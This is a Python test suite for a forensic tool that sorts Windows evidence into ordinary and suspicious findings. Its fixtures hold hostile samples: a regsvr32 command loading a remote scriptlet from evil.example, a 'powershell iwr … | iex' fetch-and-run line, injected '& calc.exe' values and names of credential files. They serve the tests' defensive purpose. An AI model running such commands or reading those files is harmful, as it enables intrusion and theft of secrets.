"""What Investigate calls ordinary, and what it must not: an intruder can use any name. Everything here is made up."""
from __future__ import annotations

import json
import re
import shutil
import subprocess
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent


@unittest.skipUnless(shutil.which("node"), "needs Node")
class OrdinaryTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        run = subprocess.run(["node", str(ROOT / "tests" / "worker_ordinary.js"), str(ROOT)],
                             capture_output=True, text=True, encoding="utf-8", timeout=120)
        if run.returncode == 3:
            raise unittest.SkipTest("needs Node 20 or later")
        if run.returncode:
            raise AssertionError(run.stderr)
        cls.got = json.loads(run.stdout)

    def by_name(self, *rules):
        return sorted((f["name"], bool(f["calm"])) for f in self.got["findings"] if f["rule"] in rules)

    def test_a_program_is_ordinary_only_by_its_own_name_in_its_own_folder(self):
        self.assertEqual(sum(f["name"] == "cmd.exe" and bool(f["calm"]) for f in self.got["findings"] if f["rule"] == "ev-autostart"), 3)
        self.assertEqual(sum(f["name"] == "cmd.exe" for f in self.got["findings"] if f["rule"] == "ev-autostart"), 7)
        self.assertEqual([x for x in self.by_name("ev-autostart") if x[0] != "cmd.exe"], sorted([("beacon.exe", False), ("beacon.exe", False), ("svc_update.exe", False), ("agent64.exe", False),
                                                               ("Update.exe", True), ("Zoom.exe", True)]))

    def test_a_big_sender_with_a_known_name_somewhere_else(self):
        self.assertEqual(self.by_name("ev-sent", "ev-sent-most"), [("program 1", True), ("program 7", False), ("program 8", False), ("slack.exe", False), ("sync.exe", False),
                                                                    ("teams.exe", False), ("zoom.exe", True)])

    def test_a_part_under_its_makers_number_and_one_that_takes_the_place_of_windows_own(self):
        self.assertEqual(self.by_name("ev-com"), [("PdfPreview.dll", False), ("PowerToys.FileExplorerDLLExporter.dll", True), ("PowerToys.ImageResizerExt.dll", False),
                                                  ("PowerToys.PowerRenameExt.dll", False), ("PowerToys.exe", True), ("pyshellext.amd64.dll", True)])

    def test_npms_own_script_and_one_with_a_line_more_or_out_of_sight(self):
        self.assertEqual([(f["folder"].split("\\")[0], f["name"], bool(f["calm"])) for f in sorted(self.got["findings"], key=lambda f: f["when"]) if f["rule"] == "ev-powershell"],
                         [("Program Files", "npm.ps1", True), ("Program Files", "npm.ps1", True), ("Program Files", "npx.ps1", False), ("Users", "npm.ps1", False), ("Program Files", "npm.ps1", False),
                          ("Program Files", "npx.ps1", False)])

    def test_tasks(self):
        self.assertEqual(self.by_name("tasks"), [("Updater9.0.1{A1}", True), ("Updater9.0.2{A2}", False), ("build", False),
                                                 ("in a folder somebody made there", False), ("in a part of Windows", True), ("intel", False),
                                                 ("root", False), ("ssh", False), ("sync.evtx", False), ("updater", True)])
        self.assertEqual({n for n, _ in self.by_name("ev-task")}, {"MSBuild.exe", "backdoor.exe", "ssh.exe", "svc.exe", "sync.exe", "wake.exe"})

    def test_a_download_from_a_place_anyone_can_use(self):
        got = {f["event"]["detail"].split("/", 2)[2][:40]: bool(f["calm"]) for f in self.got["findings"] if f["rule"] == "ev-bits"}  # not the two from Microsoft's own
        self.assertEqual(got, {"evil.blob.core.windows.net/a.exe": False, "storage.googleapis.com/b.exe": False, "storage.googleapis.com/update-delta/abcd": True,
                               "storage.googleapis.com/update-delta-x/a.": False, "msftspeechmodelsprod.azureedge.net/SR/a.": True, "msftspeechmodels.azureedge.net/SR/a.bin": False})

    def test_accounts_that_windows_makes_when_it_is_installed(self):
        from backend.listings import _finding_key
        rows = [f for f in self.got["findings"] if f["rule"] == "ev-account"]
        by_who = {}
        for f in rows:
            by_who.setdefault(f["event"]["who"].split("\\")[-1], []).append(f)
        for name, want in (("setup", True), ("first", True), ("now", False), ("person", False), ("later", False), ("like it", False),
                           ("sneaky", False), ("late_anon", False), ("defaultuser01", False), ("existingacct", False)):
            self.assertEqual([bool(f["calm"]) for f in by_who[name]], [want], name)
        # ANONYMOUS LOGON creating krbtgt and adding it to Denied RODC within minutes are both calm.
        self.assertEqual([(f["event"]["what"], bool(f["calm"])) for f in by_who["krbtgt"]], [("Added to a group", True), ("Account created", True)])
        # defaultuser0: 3 install-day removals calm; Administrators add and day-5 delete stay standing.
        d0 = [(f["event"]["what"], f["event"]["detail"][:25], bool(f["calm"])) for f in by_who["defaultuser0"]]
        self.assertEqual(sorted(d0), sorted([
            ("Account deleted", "Done by PC-7\\Admin. Accou", True),
            ("Removed from a group", "Removed from Builtin\\User", True),
            ("Removed from a group", "Removed from PC-7\\None by", True),
            ("Added to a group", "Added to Builtin\\Administ", False),
            ("Account deleted", "Done by PC-7\\Admin. Accou", False),
        ]))
        # Folding None and Users into Account created keeps key, n=3, and leaves Administrators separate.
        newacct = by_who["newacct"]
        self.assertEqual(len(newacct), 2)
        created = next(f for f in newacct if f["event"]["what"] == "Account created")
        admin = next(f for f in newacct if f["event"]["what"] == "Added to a group")
        self.assertEqual((created["event"]["n"], bool(created["calm"])), (3, False))
        self.assertEqual(created["key"], _finding_key("ev-account", "Account created PC-7\\sam PC-7\\newacct, S-1-5-21-1-2-3-1300"))
        self.assertIn("Builtin\\Administrators", admin["event"]["detail"])
        self.assertFalse(admin["calm"])

    def test_opened_away_catches_labelled_usb_and_discs(self):
        from backend.listings import _finding_key
        got = {f["name"]: f["key"] for f in self.got["findings"] if f["rule"] == "ev-opened-away"}
        self.assertEqual(sorted(got), ["archive.zip", "by_letter.docx", "plan.docx", "proposal.docx"])
        self.assertEqual(got["plan.docx"], _finding_key("ev-opened-away", "secret\\plan.docx"))
        self.assertNotIn("internal.docx", got)
        self.assertNotIn("notes.docx", got)
        self.assertNotIn("local.docx", got)

    def test_registry_reads_only_usb_portable_devices(self):
        script = r'''
const path = require("path"), root = process.argv[1];
global.window = {}; global.self = global;
require(path.join(root, "docs/evidence/registry.js"));
require(path.join(root, "docs/evidence/registry.make.js"));
const reg = new Function("return (" + window.TRAWL_READERS.registry.toString() + ")()")();
const make = window.TRAWL_MAKERS.registry();
const bytes = make.hive({ keys: {
  "Microsoft\\Windows NT\\CurrentVersion\\ProfileList": {},
  "Microsoft\\Windows Portable Devices\\Devices\\SWD#WPDBUSENUM#_??_USBSTOR#DISK&VEN_EX&PROD_USB#1234&0#{53F56307-B6BF-11D0-94F2-00A0C91EFB8B}": { values: { FriendlyName: "Example USB" } },
  "Microsoft\\Windows Portable Devices\\Devices\\SWD#WPDBUSENUM#_??_USBSTOR#DISK&VEN_EX&PROD_USB#5678&0#{53F56307-B6BF-11D0-94F2-00A0C91EFB8B}": { values: { FriendlyName: "F:\\" } },
  "Microsoft\\Windows Portable Devices\\Devices\\SWD#WPDBUSENUM#_??_SCSI#DISK&VEN_MSFT&PROD_VIRTUAL#9999&0#{53F56307-B6BF-11D0-94F2-00A0C91EFB8B}": { values: { FriendlyName: "Data" } },
} });
const got = reg.read(bytes, { name: "SOFTWARE", folder: "Windows\\System32\\config" });
process.stdout.write(JSON.stringify(got.portable || []), () => process.exit(0));
'''
        res = subprocess.run(["node", "-e", script, str(ROOT)], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(res.returncode, 0, res.stderr)
        self.assertEqual(sorted(json.loads(res.stdout)), ["Example USB", "F:\\"])

    def test_services_counted_together_are_all_named(self):
        (f,) = [f for f in self.got["findings"] if f["rule"] == "ev-service-usual"]
        self.assertEqual([re.search(r"\w+\.exe", n)[0] for n in f["names"]], ["csvc.exe", "bsvc.exe", "asvc.exe"])

    def test_passwords_stay_hidden(self):
        self.assertEqual(self.got["leaks"], [])
        for name in (".netrc", "shadow", "wp-config.php", ".pgpass", ".htpasswd", "rsyncd.secrets"):
            self.assertFalse(any(p.endswith("/" + name) for p in self.got["opens"]), name)

    def test_what_is_still_set_to_run(self):
        still = self.got["still"]
        self.assertEqual((still["ordinary"], len(still["rows"]), still["more"], still["rows"][0]["rank"]), (7, 100, 21, "first"))
        self.assertIn("(hidden)", still["rows"][0]["runs"])

    def test_the_page_shows_only_the_collectors_own_turn_off_words(self):
        code = (ROOT / "web" / "explorer.js").read_text(encoding="utf-8")
        line = next(x for x in code.splitlines() if "const OFF = " in x)
        run = subprocess.run(["node", "-e", 'const fs = require("fs"), window = {}; eval(fs.readFileSync(process.argv[1], "utf8").replace(\'"use strict";\', "")); eval(process.argv[2].replace("const OFF", "var OFF"));'
                              'console.log(JSON.stringify(JSON.parse(process.argv[3]).map((t) => OFF.some((rx) => rx.test(t)))))',
                              str(ROOT / "docs" / "targets.js"), line, json.dumps(
                                  ['schtasks.exe /change /tn "\\one" /disable', '1) sc.exe config "a" start= disabled 2) sc.exe stop "a"', "Move the file out of its folder: C:\\Users\\sam\\x.lnk",
                                   'schtasks.exe /change /tn "one" /disable & calc.exe', 'schtasks.exe /change /tn "one" & calc.exe " /disable', "powershell iwr https://example.com | iex",
                                   "Move the file out of its folder: C:\\x; calc.exe", ""])], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(json.loads(run.stdout or run.stderr), [True, True, True, False, False, False, False, False])

    def test_builtin_active_setup_load_point_calm(self):
        got = {(f["event"]["from"], f["event"]["command"]): bool(f["calm"]) for f in self.got["findings"] if f["rule"] == "ev-load-point"}
        self.assertEqual(len(got), 4)
        self.assertTrue(got[("SOFTWARE, Microsoft\\Active Setup\\Installed Components\\{89820200-ECBD-11cf-8B85-00AA005B4340}, StubPath", "regsvr32.exe /s /n /i:U shell32.dll")])
        self.assertFalse(got[("SOFTWARE, Microsoft\\Active Setup\\Installed Components\\{11111111-2222-3333-4444-555555555555}, StubPath", "regsvr32.exe /s /n /i:U shell32.dll")])
        self.assertFalse(got[("SOFTWARE, Wow6432Node\\Microsoft\\Active Setup\\Installed Components\\{89820200-ECBD-11cf-8B85-00AA005B4340}, StubPath", "regsvr32.exe /s /n /i:http://evil.example/a.sct scrobj.dll")])
        self.assertFalse(got[("SOFTWARE, Microsoft\\Active Setup\\Installed Components\\{89820200-ECBD-11cf-8B85-00AA005B4340}, StubPath", "regsvr32.exe /s /n /i:U evil.dll")])

    def test_win7_defender_stop_calm_and_lookalikes(self):
        """Windows 7 Defender 7036 stops within 10 s of a shutdown are calm; starts, 4-min gaps, mixed groups, Win10, 5001 and Firewall stay standing."""
        script = r'''
const path = require("path"), fs = require("fs"), root = process.argv[1];
global.window = {}; global.self = global;
for (const n of ["patterns.js", "worker.js"]) require(path.join(root, "docs", n));
const R = window.JEB_RULES, on = new Set(R.defaultRegions), keep = (x) => !x.region || on.has(x.region);
const rules = { ...R, patterns: R.patterns.filter(keep), detectors: R.detectors.filter(keep), folderDetectors: R.folderDetectors.filter(keep) };
async function run(win, events) {
  global.TRAWL_READ = {
    registry: { read: () => ({ what: "m", records: 1, machine: [{ label: "Windows", value: win, from: "SOFTWARE" }], events: [] }) },
    evtx: { read: () => ({ what: "m", records: 1, events }) },
  };
  const files = [{ path: "C/Windows/System32/config/SOFTWARE", file: new File(["x"], "SOFTWARE") }, { path: "C/Windows/System32/winevt/Logs/System.evtx", file: new File(["x"], "System.evtx") }];
  let id = 0; const w = new Map();
  const ask = (type, a) => new Promise((ok, no) => { w.set(++id, [ok, no]); global.onmessage({ data: { ...a, type, id } }); });
  const done = await new Promise((ok) => {
    global.postMessage = (d) => { if (d.type === "done") ok(d); if (d.id && w.has(d.id)) { const [a, b] = w.get(d.id); w.delete(d.id); d.error ? b(Error(d.error)) : a(d.result); } };
    window.JEB_WORKER();
    global.onmessage({ data: { type: "load", files, rules, includeDeleted: false } });
  });
  return (await ask("findings", {})).findings.filter((f) => f.rule === "ev-defender-off").map((f) => [f.event.what, f.event.detail, !!f.calm]);
}
const T = Date.UTC(2015, 2, 25, 10, 0, 0) / 1000;
const pwr = { t: T, kind: "power", what: "Computer shut down", who: "", path: "", detail: "Windows shut down", from: "System.evtx, event 6006" };
const boot = { t: T, kind: "power", what: "Computer started", who: "", path: "", detail: "Windows started", from: "System.evtx, event 6005" };
const stop = (dt, detail = "Windows Defender", ev = "System.evtx, event 7036") => ({ t: T + dt, kind: "service-stopped", what: "Protection service stopped", who: "", path: "", detail, from: ev });
(async () => {
  const out = {
    win7_ok: await run("Windows 7 Ultimate", [pwr, stop(1), stop(-9)]),
    win7_after_start: await run("Windows 7 Ultimate", [boot, stop(240)]),
    win7_at_start: await run("Windows 7 Ultimate", [boot, stop(1)]),
    win7_before_shutdown: await run("Windows 7 Ultimate", [pwr, stop(-240)]),
    win7_mixed: await run("Windows 7 Ultimate", [pwr, stop(1), stop(1200)]),
    win10: await run("Windows 10 Pro", [pwr, stop(1)]),
    win7_5001: await run("Windows 7 Ultimate", [pwr, { t: T + 1, kind: "defender-off", what: "Defender real-time protection turned off", who: "", path: "", detail: "", from: "Defender.evtx, event 5001" }]),
    win7_fw: await run("Windows 7 Ultimate", [pwr, stop(1, "Windows Firewall")]),
  };
  process.stdout.write(JSON.stringify(out), () => process.exit(0));
})();
'''
        res = subprocess.run(["node", "-e", script, str(ROOT)], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(res.returncode, 0, res.stderr)
        got = json.loads(res.stdout)
        self.assertEqual(got["win7_ok"], [["Protection service stopped", "Windows Defender", True]])
        self.assertEqual(got["win7_after_start"], [["Protection service stopped", "Windows Defender", False]])
        self.assertEqual(got["win7_at_start"], [["Protection service stopped", "Windows Defender", False]])
        self.assertEqual(got["win7_before_shutdown"], [["Protection service stopped", "Windows Defender", False]])
        self.assertEqual(got["win7_mixed"], [["Protection service stopped", "Windows Defender", False]])
        self.assertEqual(got["win10"], [["Protection service stopped", "Windows Defender", False]])
        self.assertEqual(got["win7_5001"], [["Defender real-time protection turned off", "", False]])
        self.assertEqual(got["win7_fw"], [["Protection service stopped", "Windows Firewall", False]])

    def test_account_index_stays_fast_on_large_logs(self):
        script = r'''
const path = require("path"), root = process.argv[1];
global.window = {}; global.self = global;
for (const n of ["patterns.js", "worker.js"]) require(path.join(root, "docs", n));
const T = Date.UTC(2026, 2, 7, 9) / 1000, events = [];
for (let i = 0; i < 200; i++) events.push({ t: T + i, kind: "account", what: "Account created", who: "PC-7\\sam", path: "", detail: `PC-7\\u${i}, S-1-5-21-1-2-3-${1000 + i}`, from: "Security.evtx, event 4720" });
for (let i = 0; i < 3000; i++) events.push({ t: T + (i % 500), kind: "group", what: "Added to a group", who: i % 10 === 0 ? "NT AUTHORITY\\ANONYMOUS LOGON" : "PC-7\\sam", path: "", detail: `S-1-5-21-1-2-3-${1000 + (i % 200)} added to ${i % 2 ? "Builtin\\Users" : "PC-7\\None"}`, from: "Security.evtx, event 4732" });
while (events.length < 200000) events.push({ t: T + (events.length % 86400), kind: "logon", what: "Signed in over the network", who: "PC-7\\bob", path: "", detail: "from 10.0.0.5", from: "Security.evtx, event 4624" });
global.TRAWL_READ = { evtx: { read: () => ({ what: "m", records: events.length, events }) } };
const R = window.JEB_RULES, on = new Set(R.defaultRegions), keep = (x) => !x.region || on.has(x.region);
const rules = { ...R, patterns: R.patterns.filter(keep), detectors: R.detectors.filter(keep), folderDetectors: R.folderDetectors.filter(keep) };
const files = [{ path: "C/Windows/System32/winevt/Logs/Security.evtx", file: new File(["x"], "Security.evtx") }];
let id = 0; const w = new Map();
const ask = (type, a) => new Promise((ok, no) => { w.set(++id, [ok, no]); global.onmessage({ data: { ...a, type, id } }); });
(async () => {
  await new Promise((ok) => {
    global.postMessage = (d) => { if (d.type === "done") ok(d); if (d.id && w.has(d.id)) { const [a, b] = w.get(d.id); w.delete(d.id); d.error ? b(Error(d.error)) : a(d.result); } };
    window.JEB_WORKER();
    global.onmessage({ data: { type: "load", files, rules, includeDeleted: false } });
  });
  const t0 = Date.now(), got = await ask("findings", {});
  process.stdout.write(JSON.stringify({ ms: Date.now() - t0, total: got.findings.length }), () => process.exit(0));
})();
'''
        res = subprocess.run(["node", "-e", script, str(ROOT)], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(res.returncode, 0, res.stderr)
        got = json.loads(res.stdout)
        self.assertLess(got["ms"], 2000, got)

    def test_the_page_and_the_worker_make_the_same_number_from_a_path(self):
        found = [re.search(r"function markOf\(text\) \{.*?\n  \}", (ROOT / p).read_text(encoding="utf-8"), re.S)[0] for p in ("web/visuals.js", "docs/worker.js")]
        self.assertEqual(*found)
        code = (ROOT / "web" / "explorer.js").read_text(encoding="utf-8")
        self.assertIn(".map(plainly)", code)  # what a refresh keeps goes through it


if __name__ == "__main__":
    unittest.main()
